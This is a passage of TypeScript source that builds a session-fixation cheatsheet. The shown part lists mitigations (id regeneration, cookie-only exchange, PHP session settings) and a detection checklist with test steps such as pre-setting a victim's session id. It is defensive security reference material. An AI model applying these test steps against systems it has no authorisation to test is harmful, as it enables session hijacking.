                        'Reject attacker-supplied session ids; only accept server-generated ids',
                        'Reject session ids in URL parameters / GET / POST / custom headers; restrict exchange to cookies',
                        'Do not accept other exchange mechanisms; test all accepted mechanisms',
                        'PHP session_regenerate_id(true); destroy old session',
                        'J2EE invalidate + create new session; change sessionid cookie',
                        'ASP.NET sessionid renewal; secondary random cookie + session var match else invalidate + re-login',
                        'Framework session.use_only_cookies = On',
                        'session.use_strict_mode = On (PHP)',
                        'session.use_trans_sid = Off (PHP)',
                        'Do not disable session id validation; do not accept session ids from clients to create ids',
                        'Session timeouts and idle renewal',
                        'Session adoption prevention',
                        'Logout invalidates server-side session, not just client cookie',
                        'Session fixation + login CSRF chain',
                    ],
                },
                detection: {
                    title: 'Detection & Checklist',
                    items: [
                        'Session id unchanged before and after login → vulnerable',
                        'Attacker-known id authenticated for victim → vulnerable',
                        'Session id accepted from query/POST/header → vulnerable',
                        'Predictable ids (sequential, timestamp, username-based) → vulnerable',
                        'No rotation on privilege escalation → vulnerable',
                        'Existing session not invalidated before new authenticated session → vulnerable',
                        'Logout does not invalidate server-side session → check',
                        'Subdomain can set parent-domain cookies → check',
                        'Session id in URLs in logs/Referer → check',
                        'Cookie missing HttpOnly / Secure / SameSite → check',
                        'Framework built-ins preferred; review vulnerable versions; update',
                        'Two-browser test with pre-set session id; authenticate; test id reuse',
                        'Test separate session tokens per request to defeat session locking',
                        'Sources: OWASP Session Management; CWE-384; framework docs',
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                payloads: 'Fixation Vectors',
                ids: 'Session IDs & Cookies',
                flow: 'Attack Flow',
                rotation: 'Rotation & Framework Checks',
                detection: 'Detection & Checklist',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('Session Fixation Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'Session Fixation' }),
    },
];
